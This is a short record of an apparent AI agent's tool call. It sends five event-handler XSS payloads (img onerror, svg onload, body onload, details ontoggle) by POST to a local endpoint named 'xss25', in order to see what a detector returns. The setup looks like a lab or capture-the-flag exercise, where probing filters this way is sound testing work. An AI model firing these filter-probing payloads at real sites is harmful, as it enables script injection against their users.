# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试无引号/双引号的标签事件型 XSS 载荷，观察检测器返回","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"content-type":"application/x-www-form-urlencoded","form":{"solution":"{{params(p)}}"},"fuzztag":true,"max-body-size":2048,"max-requests":10,"method":"POST","timeout":20,"url":"http://127.0.0.1:32913/xss25","variables":{"p":["\u003cimg src=x onerror=alert(\"XSS\")\u003e","\u003csvg onload=alert(\"XSS\")\u003e","\u003cimg src=x onerror=alert(/XSS/.source)\u003e","\u003cbody onload=alert(\"XSS\")\u003e","\u003cdetails open ontoggle=alert(\"XSS\")\u003e"]}},"identifier":"probe_xss_payloads"}
```

